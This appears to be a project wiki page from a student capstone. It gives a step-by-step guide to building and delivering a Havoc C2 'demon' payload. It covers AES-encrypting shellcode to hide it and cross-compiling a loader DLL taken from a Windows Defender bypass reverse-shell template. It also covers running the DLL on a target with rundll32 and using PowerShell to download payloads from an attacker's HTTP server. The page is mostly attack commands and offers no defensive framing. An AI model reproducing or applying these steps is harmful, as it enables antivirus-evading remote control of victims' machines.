### Create a DLL Demon

Generate a new payload, only changes are format should be `Windows Shellcode`
![image](https://github.com/Duncanqwe/Capstone/assets/70866959/a34034af-edf9-40d9-9ff3-1174279303dc)

### Hide Shellcode

[This](https://github.com/Duncanqwe/Capstone/blob/efaae028e8c3762bb94a25826ae160abe4012a36/aes.py) edited AES script allows you to hide the demon's shellcode [(original)](https://github.com/TheD1rkMtr/Shellcode-Hide/blob/main/3%20-%20Encrypting/1%20-%20AES/AES_cryptor.py)

Copy the code into a `.py` file, in this example I use `aes.py`

after you save the file run:
```
pip install pycryptodome
```

> **PyCryptoDome:** Is a secure cryptographic library for Python that is suitable for a wide range of cryptographic needs

```
python aes.py ~/Downloads/scripts/testshelldemon.x64.bin
```

> Hint: run just python `filename.py` to see usage 

### Cross Compile with x86_64

Use [this](https://github.com/Duncanqwe/Capstone/blob/efaae028e8c3762bb94a25826ae160abe4012a36/new.loader.cpp) edited Meterpreter Reverse Shell [(original)](https://github.com/gemini-security/Bypass-Windows-Defender-with-CPP-.DLL-Payload-File---Meterpreter-Reverse-Shell/blob/main/template.cpp)
> **Meterpreter:** This is a type of payload within the Metasploit framework. Meterpreter stands for 'Meta-Interpreter' and is an advanced, dynamically extensible payload. It operates entirely in memory and provides extensive control over an exploited target machine, allowing for advanced functions such as uploading/downloading files, capturing screenshots, and controlling the system's webcam and microphone.

Copy the code into a `.cpp` file, in this example I use `new.loader.cpp`

Next use the following [x86_64](https://github.com/Duncanqwe/Capstone/wiki/Tools-and-Command-Breakdown#x86_64) command to cross compile the reverse shell 
```
x86_64-w64-mingw32-g++ -shared --static new.loader.cpp -o new.loader.dll -fpermissive
```
>** Hint:** if this code does run the first time try running just `x86_64`

![image](https://github.com/Duncanqwe/Capstone/assets/70866959/6a18bd71-a895-4608-a2b2-8a3bd6a1223c)

### Move the dll file

Once compiled, move to the windows machine and move to where you want to file stored

After that move the dll file to the target windows machine
```
scp kali@`Kali IP`:~/Downloads/scripts/new.loader.dll .
```

then to execute the file run
```
rundll32.exe <filename.dll>, DllRegisterServer
```

If the dll is executed successfully you will see this:

![image](https://github.com/Duncanqwe/Capstone/assets/70866959/bbeb6ee9-616e-4591-aef9-ec430f07dfd4)

> Windows POV

![image](https://github.com/Duncanqwe/Capstone/assets/70866959/1cb000df-64b7-4ee4-82a5-f57f3bc231b0)

> Kali/Havoc POV

## Moving files with http server

On kali box, cd to the demon or dll file, then run this
```
sudo python3 -m http.server 8080
```

In Havoc run the this command 
```
powershell Invoke-Webrequest -URI http://<kali ip>:8080/demon.exe -OutFile <demon payload> or <dll file>
```

If it is an exe file
```
powershell .\<exe file>
```

If it is an exe file
```
powershell rundll32.exe <filename.dll>, DllRegisterServer
```

## References taken from [this](https://www.youtube.com/watch?v=DXJNWiZJGko&t=682s) but added onto since it didn't achieve everything I was looking for